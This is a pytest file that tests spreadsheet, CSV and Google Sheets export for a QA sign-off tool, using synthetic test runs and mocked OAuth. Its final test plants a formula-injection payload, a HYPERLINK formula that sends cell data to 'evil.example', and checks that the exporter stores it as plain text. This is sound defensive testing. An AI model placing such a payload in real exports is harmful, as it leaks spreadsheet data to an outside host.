"""Offline tests for Excel (.xlsx), CSV, and Google Sheets export modules."""

from __future__ import annotations

import csv
import io
import json
import urllib.error
from pathlib import Path
from types import SimpleNamespace
from typing import Any, Self
from unittest.mock import MagicMock

import pytest
from openpyxl import load_workbook

from app.core.config import Settings
from app.signoff.export_sheet import export_csv, export_xlsx
from app.signoff.google_sheets import (
    GOOGLE_DRIVE_FILE_SCOPE,
    GOOGLE_SCOPES,
    GoogleSheetsError,
    build_oauth_url,
    complete_oauth_callback,
    disconnect_google,
    google_status,
    list_drive_spreadsheets,
    upload_xlsx_as_google_sheet,
)


def _synthetic_run(*, with_executions: bool = False) -> dict[str, Any]:
    cases = [
        {
            "id": "tc_1",
            "test_id": "HP-01",
            "dimension": "happy_path",
            "title": "Standard user logs in successfully",
            "severity": "critical",
            "persona": "standard_user",
            "preconditions": "User is on the SwagLabs login page.",
            "navigation_goal": "Enter standard_user credentials and click Login.",
            "expected_observable_assertion": "Inventory page is displayed.",
            "source_req_ids": ["REQ-LOGIN-01"],
            "approved": True,
            "review_note": "",
        },
        {
            "id": "tc_2",
            "test_id": "NEG-01",
            "dimension": "negative_auth",
            "title": "Locked out user is rejected",
            "severity": "medium",
            "persona": "locked_out_user",
            "preconditions": "",
            "navigation_goal": "Attempt login with locked_out_user.",
            "expected_observable_assertion": "Locked out error banner appears.",
            "source_req_ids": ["REQ-LOGIN-01", "REQ-SEC-01"],
            "approved": True,
            "review_note": "Verify banner text.",
        },
        {
            "id": "tc_3",
            "test_id": "EDGE-01",
            "dimension": "edge_boundary",
            "title": "Cart badge updates on item add",
            "severity": "high",
            "persona": "standard_user",
            "preconditions": "Logged in.",
            "navigation_goal": "Add one backpack to cart.",
            "expected_observable_assertion": "Cart badge shows 1.",
            "source_req_ids": ["REQ-CART-01"],
            "approved": True,
            "review_note": "",
        },
        {
            "id": "tc_4",
            "test_id": "TC-MAN-01",
            "dimension": "manual",
            "title": "Unapproved optional check",
            "severity": "low",
            "persona": "standard_user",
            "preconditions": "",
            "navigation_goal": "Open menu and check about link.",
            "expected_observable_assertion": "About page loads.",
            "source_req_ids": [],
            "approved": False,
            "review_note": "Out of scope for v1.",
        },
    ]
    executions: list[dict[str, Any]] = []
    if with_executions:
        executions = [
            {
                "id": "ex_1",
                "test_case_id": "tc_1",
                "test_id": "HP-01",
                "worker_name": "browser-runner-1",
                "outcome": "test_passed",
                "failure_reason": None,
                "steps_taken": 3,
                "max_steps": 15,
                "duration_ms": 950.0,
                "evidence_summary": "Inventory heading visible after login.",
                "console_errors": [],
                "trajectory": [
                    {
                        "step": 1,
                        "url": "https://example.test/",
                        "action": "fill",
                        "target": "[1] username",
                        "thought": "Fill username",
                        "outcome": "in_progress",
                        "screenshot_path": "artifacts/sit_demo_101/runs/r1/step_01.webp",
                    }
                ],
                "final_screenshot_path": "artifacts/sit_demo_101/runs/r1/step_01.webp",
                "started_at": "2026-04-01T10:00:00+00:00",
                "completed_at": "2026-04-01T10:00:05+00:00",
            },
            {
                "id": "ex_2",
                "test_case_id": "tc_2",
                "test_id": "NEG-01",
                "worker_name": "browser-runner-2",
                "outcome": "bug_detected",
                "failure_reason": None,
                "steps_taken": 2,
                "max_steps": 15,
                "duration_ms": 1100.0,
                "evidence_summary": "Missing locked out message.",
                "console_errors": ["TypeError: banner is null"],
                "trajectory": [
                    {
                        "step": 1,
                        "url": "https://example.test/",
                        "action": "click",
                        "target": "[2] login",
                        "thought": "Click login",
                        "outcome": "bug_detected",
                        "screenshot_path": "artifacts/sit_demo_101/runs/r2/step_01.webp",
                    }
                ],
                "final_screenshot_path": "artifacts/sit_demo_101/runs/r2/step_01.webp",
                "started_at": "2026-04-01T10:01:00+00:00",
                "completed_at": "2026-04-01T10:01:04+00:00",
            },
            {
                "id": "ex_3",
                "test_case_id": "tc_3",
                "test_id": "EDGE-01",
                "worker_name": "browser-runner-1",
                "outcome": "agent_blocked",
                "failure_reason": "loop_detected",
                "steps_taken": 4,
                "max_steps": 15,
                "duration_ms": 1400.0,
                "evidence_summary": "Button did not respond after 3 clicks.",
                "console_errors": [],
                "trajectory": [],
                "final_screenshot_path": None,
                "started_at": "2026-04-01T10:02:00+00:00",
                "completed_at": "2026-04-01T10:02:06+00:00",
            },
        ]
    return {
        "id": "sit_demo_101",
        "title": "SwagLabs Checkout SIT",
        "target_url": "https://example.test/",
        "requirements": [
            {"req_id": "REQ-LOGIN-01", "title": "Authentication", "source": "pasted", "excerpt": "..."},
            {"req_id": "REQ-CART-01", "title": "Shopping Cart", "source": "pasted", "excerpt": "..."},
        ],
        "spec_notes": [
            {
                "kind": "assumption",
                "label": "Session timeout",
                "detail": "Assumed 15 minute idle timeout for DEMO-101.",
            }
        ],
        "test_cases": cases,
        "executions": executions,
        "signoff": None,
    }


def test_export_xlsx_pre_execution_structure_and_formulas() -> None:
    run = _synthetic_run(with_executions=False)
    raw = export_xlsx(run, project_no="DEMO-101", created_by="QA Lead")
    assert raw[:2] == b"PK"

    wb = load_workbook(io.BytesIO(raw), data_only=False)
    assert wb.sheetnames == ["RTM", "Test Script", "Defect List", "Note"]

    ws_rtm = wb["RTM"]
    assert ws_rtm["A1"].value == "Project Name"
    assert ws_rtm["B1"].value == "SwagLabs Checkout SIT"
    assert ws_rtm["A3"].value == "Project No"
    assert ws_rtm["B3"].value == "DEMO-101"
    assert ws_rtm["A5"].value == "Created By"
    assert ws_rtm["B5"].value == "QA Lead"

    # Legend D1:I5
    assert ws_rtm["D2"].value == "P1 - Critical"
    assert ws_rtm["D3"].value == "P2 - High"
    assert ws_rtm["D4"].value == "P3 - Medium"
    assert ws_rtm["D5"].value == "P4 - Low"

    # Status summary A9:C21
    assert ws_rtm["A10"].value == "Total Case"
    assert ws_rtm["B10"].value == "=SUM(C27:C29)"
    assert ws_rtm["B12"].value == "=SUM(D27:D29)"
    assert ws_rtm["C12"].value == "=IF($B$10=0,0,B12/$B$10)"
    assert ws_rtm["B20"].value == "=COUNTA('Defect List'!B18:B1000)"

    # PieChart helper L12:M15 & chart anchor
    assert [(ws_rtm[f"L{r}"].value, ws_rtm[f"M{r}"].value) for r in range(12, 16)] == [
        ("Passed", "=B12"),
        ("Failed", "=B14"),
        ("Not Tested", "=B16"),
        ("Drop", "=B18"),
    ]
    assert len(ws_rtm._charts) == 1
    assert ws_rtm._charts[0].title is not None

    # RTM rows 27..29 (REQ-LOGIN-01, REQ-CART-01, GEN-01)
    assert ws_rtm["A24"].value == "Requirement Traceability Matrix"
    assert ws_rtm["A27"].value == "REQ-LOGIN-01"
    assert ws_rtm["B27"].value == "REQ-LOGIN-01 - Authentication"
    assert ws_rtm["B27"].hyperlink.location == "'Test Script'!A2"
    assert ws_rtm["C27"].value == '=COUNTIFS(\'Test Script\'!A:A,$A27&"-*")'
    assert "REPT(" in str(ws_rtm["H27"].value)
    assert ws_rtm["I27"].value == "P1 - Critical"
    assert ws_rtm["A28"].value == "REQ-CART-01"
    assert ws_rtm["I28"].value == "P2 - High"
    assert ws_rtm["A29"].value == "GEN-01"
    assert ws_rtm["I29"].value == "P4 - Low"

    # Sheet 2: Test Script
    ws_ts = wb["Test Script"]
    assert ws_ts.freeze_panes == "A2"
    assert ws_ts.auto_filter.ref == "A1:N8"
    assert ws_ts["A2"].value == "-- REQ-LOGIN-01: Authentication --"
    assert ws_ts["N2"].value == "P1 - Critical"
    assert ws_ts["A3"].value == "REQ-LOGIN-01-01"
    assert ws_ts["C3"].value == "Positive"
    assert ws_ts["I3"].value == "Not Tested"
    assert "1. Precondition:" in ws_ts["G3"].value
    assert ws_ts["A4"].value == "REQ-LOGIN-01-02"
    assert ws_ts["C4"].value == "Negative"
    assert "NEG-01" in ws_ts["M4"].value and "REQ-SEC-01" in ws_ts["M4"].value
    assert ws_ts["A8"].value == "GEN-01-01"
    assert ws_ts["C8"].value == "Custom"
    assert ws_ts["I8"].value == "Drop"
    assert len(ws_ts.data_validations.dataValidation) == 1

    # Sheet 4: Note
    ws_note = wb["Note"]
    note_text = "\n".join(
        str(c.value) for row in ws_note.iter_rows() for c in row if c.value is not None
    )
    assert "Session timeout" in note_text
    assert "P1 - Critical" in note_text


def test_export_xlsx_post_execution_defects_and_blocked() -> None:
    run = _synthetic_run(with_executions=True)
    raw = export_xlsx(run, project_name="Custom Override")
    wb = load_workbook(io.BytesIO(raw), data_only=False)

    assert wb["RTM"]["B1"].value == "Custom Override"
    ws_ts = wb["Test Script"]
    assert ws_ts["I3"].value == "Passed"
    assert ws_ts["J3"].value == "browser-runner-1"
    assert ws_ts["K3"].value == "2026-04-01"
    assert ws_ts["I4"].value == "Failed"
    assert ws_ts["I6"].value == "Not Tested"
    assert ws_ts["L6"].value.startswith("BLOCKED (loop_detected):")

    ws_def = wb["Defect List"]
    assert ws_def["B4"].value == "=COUNTA(G18:G1000)"
    assert ws_def["A18"].value == 1
    assert "NEG-01" in ws_def["B18"].value
    assert ws_def["D18"].value == "2026-04-01"
    assert ws_def["G18"].value == "Open"
    assert "TypeError: banner is null" in ws_def["H18"].value
    assert "step_01.webp" in ws_def["H18"].value


def test_export_csv_utf8_bom_and_rows() -> None:
    run = _synthetic_run(with_executions=True)
    text = export_csv(run)
    assert text.startswith("\ufeff")
    rows = list(csv.reader(io.StringIO(text.lstrip("\ufeff"))))
    assert len(rows) == 5
    assert rows[0][0] == "TC ID"
    assert len(rows[0]) == 14
    assert [r[0] for r in rows[1:]] == [
        "REQ-LOGIN-01-01",
        "REQ-LOGIN-01-02",
        "REQ-CART-01-01",
        "GEN-01-01",
    ]
    assert [r[8] for r in rows[1:]] == ["Passed", "Failed", "Not Tested", "Drop"]


def test_google_sheets_status_oauth_and_upload(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    token_path = tmp_path / "google_token.json"
    cfg_none = Settings(
        google_oauth_client_secrets="",
        google_service_account_file="",
        google_token_path=str(token_path),
    )
    assert google_status(cfg_none) == {
        "configured": False,
        "connected": False,
        "mode": None,
        "can_import": False,
    }
    with pytest.raises(GoogleSheetsError) as exc501:
        build_oauth_url(cfg_none)
    assert exc501.value.status_code == 501
    with pytest.raises(GoogleSheetsError) as up501:
        upload_xlsx_as_google_sheet(b"PK", title="Test", settings=cfg_none)
    assert up501.value.status_code == 501

    secrets_file = tmp_path / "client_secret.json"
    secrets_file.write_text('{"installed":{"client_id":"cid"}}', encoding="utf-8")
    cfg_oauth = Settings(
        google_oauth_client_secrets=str(secrets_file),
        google_drive_folder_id="folder_123",
        google_token_path=str(token_path),
    )
    assert google_status(cfg_oauth) == {
        "configured": True,
        "connected": False,
        "mode": "oauth",
        "can_import": False,
    }
    with pytest.raises(GoogleSheetsError) as up401:
        upload_xlsx_as_google_sheet(b"PK", title="Test", settings=cfg_oauth)
    assert up401.value.status_code == 401

    fake_creds = SimpleNamespace(
        to_json=lambda: json.dumps(
            {"token": "tok_1", "refresh_token": "ref_1", "scopes": GOOGLE_SCOPES}
        ),
        valid=True,
        expired=False,
        refresh_token="ref_1",
        token="tok_1",
        scopes=GOOGLE_SCOPES,
    )
    fake_flow = MagicMock()
    fake_flow.authorization_url.return_value = (
        "https://accounts.google.com/o/oauth2/auth?state=st1",
        "st1",
    )
    fake_flow.credentials = fake_creds
    monkeypatch.setattr(
        "app.signoff.google_sheets.Flow.from_client_secrets_file", lambda *a, **k: fake_flow
    )

    url, state = build_oauth_url(cfg_oauth)
    assert state == "st1" and url.startswith("https://")

    with pytest.raises(GoogleSheetsError) as bad_state:
        complete_oauth_callback("code1", "wrong", expected_state="st1", settings=cfg_oauth)
    assert bad_state.value.status_code == 400

    complete_oauth_callback("code1", "st1", expected_state="st1", settings=cfg_oauth)
    assert token_path.is_file()
    assert google_status(cfg_oauth) == {
        "configured": True,
        "connected": True,
        "mode": "oauth",
        "can_import": True,
    }

    monkeypatch.setattr(
        "app.signoff.google_sheets.Credentials.from_authorized_user_file",
        lambda *a, **k: fake_creds,
    )

    seen_requests: list[urllib.request.Request] = []

    class _FakeResp:
        def __init__(self, payload: dict[str, Any]) -> None:
            self._data = json.dumps(payload).encode("utf-8")

        def read(self) -> bytes:
            return self._data

        def __enter__(self) -> Self:
            return self

        def __exit__(self, *_a: object) -> None:
            return None

    def _fake_urlopen(req: urllib.request.Request, timeout: int = 30) -> _FakeResp:
        seen_requests.append(req)
        return _FakeResp(
            {
                "id": "sheet_99",
                "webViewLink": "https://docs.google.com/spreadsheets/d/sheet_99",
                "name": "Demo Sheet",
            }
        )

    monkeypatch.setattr("app.signoff.google_sheets.urllib.request.urlopen", _fake_urlopen)
    out = upload_xlsx_as_google_sheet(b"PK_XLSX", title="Demo Sheet", settings=cfg_oauth)
    assert out == {
        "spreadsheet_id": "sheet_99",
        "url": "https://docs.google.com/spreadsheets/d/sheet_99",
        "title": "Demo Sheet",
    }
    assert seen_requests[0].headers["Authorization"] == "Bearer tok_1"
    assert b"folder_123" in seen_requests[0].data  # type: ignore[operator]
    assert b"PK_XLSX" in seen_requests[0].data  # type: ignore[operator]

    def _err_urlopen(*_a: Any, **_k: Any) -> Any:
        raise urllib.error.HTTPError("https://upload", 500, "Server Error", {}, io.BytesIO(b"fail"))  # type: ignore[arg-type]

    monkeypatch.setattr("app.signoff.google_sheets.urllib.request.urlopen", _err_urlopen)
    with pytest.raises(GoogleSheetsError) as up502:
        upload_xlsx_as_google_sheet(b"PK", title="Demo Sheet", settings=cfg_oauth)
    assert up502.value.status_code == 502

    disconnect_google(cfg_oauth)
    assert not token_path.exists()
    assert google_status(cfg_oauth)["connected"] is False
    assert google_status(cfg_oauth)["can_import"] is False


def test_google_legacy_drive_file_only_token(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    secrets_file = tmp_path / "client_secret.json"
    secrets_file.write_text('{"installed":{"client_id":"cid"}}', encoding="utf-8")
    token_path = tmp_path / "legacy_token.json"
    token_path.write_text(
        json.dumps(
            {
                "token": "legacy_tok",
                "refresh_token": "legacy_ref",
                "scopes": [GOOGLE_DRIVE_FILE_SCOPE],
            }
        ),
        encoding="utf-8",
    )
    cfg = Settings(
        google_oauth_client_secrets=str(secrets_file),
        google_token_path=str(token_path),
    )
    assert google_status(cfg) == {
        "configured": True,
        "connected": True,
        "mode": "oauth",
        "can_import": False,
    }

    legacy_creds = SimpleNamespace(
        valid=True,
        expired=False,
        refresh_token="legacy_ref",
        token="legacy_tok",
        scopes=[GOOGLE_DRIVE_FILE_SCOPE],
    )
    monkeypatch.setattr(
        "app.signoff.google_sheets.Credentials.from_authorized_user_file",
        lambda *a, **k: legacy_creds,
    )

    class _Resp:
        def read(self) -> bytes:
            return b'{"id":"legacy_sheet_1"}'

        def __enter__(self) -> Self:
            return self

        def __exit__(self, *_a: object) -> None:
            return None

    monkeypatch.setattr(
        "app.signoff.google_sheets.urllib.request.urlopen", lambda *_a, **_k: _Resp()
    )
    uploaded = upload_xlsx_as_google_sheet(b"PK", title="Legacy Upload", settings=cfg)
    assert uploaded["spreadsheet_id"] == "legacy_sheet_1"

    with pytest.raises(GoogleSheetsError) as exc403:
        list_drive_spreadsheets(settings=cfg)
    assert exc403.value.status_code == 403
    assert exc403.value.code == "google_scope_missing"


def test_google_sheets_service_account_mode(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    sa_file = tmp_path / "sa.json"
    sa_file.write_text('{"type":"service_account"}', encoding="utf-8")
    cfg = Settings(google_service_account_file=str(sa_file))
    assert google_status(cfg) == {
        "configured": True,
        "connected": True,
        "mode": "service_account",
        "can_import": True,
    }

    fake_sa_creds = SimpleNamespace(valid=True, token="sa_tok", refresh=lambda _r: None)
    monkeypatch.setattr(
        "app.signoff.google_sheets.service_account.Credentials.from_service_account_file",
        lambda *a, **k: fake_sa_creds,
    )

    class _Resp:
        def read(self) -> bytes:
            return b'{"id":"sa_sheet_1"}'

        def __enter__(self) -> Self:
            return self

        def __exit__(self, *_a: object) -> None:
            return None

    monkeypatch.setattr("app.signoff.google_sheets.urllib.request.urlopen", lambda *_a, **_k: _Resp())
    res = upload_xlsx_as_google_sheet(b"PK", title="SA Sheet", settings=cfg)
    assert res["spreadsheet_id"] == "sa_sheet_1"
    assert res["url"] == "https://docs.google.com/spreadsheets/d/sa_sheet_1/edit"


def test_deviation_notes_and_blocker_action_in_signoff_and_sheet() -> None:
    from app.signoff.generator import compute_signoff_facts, render_markdown

    run = _synthetic_run(with_executions=True)
    run["executions"][0]["deviation_notes"] = ["Button labeled 'Add item' instead of 'Add'"]
    run["executions"][2]["failure_reason"] = "precondition_unmet"
    run["executions"][2]["blocker_action_needed"] = "Seed at least one active order record."

    facts = compute_signoff_facts(run)
    assert facts["deviations"] == [{"test_id": "HP-01", "note": "Button labeled 'Add item' instead of 'Add'"}]
    assert "Action needed: Seed at least one active order record." in facts["coverage_gaps"][0]["reason"]

    md = render_markdown(
        run,
        {
            **facts,
            "executive_summary": ["Summary bullet"],
            "release_recommendation_note": "Fix gaps",
            "llm_used": False,
            "generated_at": "2026-12-13T00:00:00Z",
        },
    )
    assert "## Execution Deviations & Caveats" in md
    assert "Button labeled 'Add item' instead of 'Add'" in md

    csv_text = export_csv(run)
    assert "[Deviation] Button labeled 'Add item' instead of 'Add'" in csv_text
    assert "Action needed: Seed at least one active order record." in csv_text



def test_exports_keep_planted_formulas_as_text() -> None:
    run = _synthetic_run(with_executions=True)
    evil = '=HYPERLINK("http://evil.example/?d="&A1,"click")'
    run["test_cases"][0]["title"] = evil
    run["test_cases"][1]["title"] = "+1+1"

    wb = load_workbook(io.BytesIO(export_xlsx(run, project_name="=1+1")))
    planted = [
        c for ws in wb.worksheets for row in ws.iter_rows() for c in row if c.value in (evil, "=1+1")
    ]
    assert planted
    assert all(c.data_type == "s" for c in planted)
    # Formulas the exporter builds itself stay live.
    assert wb["Defect List"]["B4"].data_type == "f"
    assert wb["RTM"]["C27"].data_type == "f"

    rows = list(csv.reader(io.StringIO(export_csv(run).lstrip("﻿"))))
    titles = {r[1] for r in rows[1:]}
    assert "'" + evil in titles
    assert "'+1+1" in titles
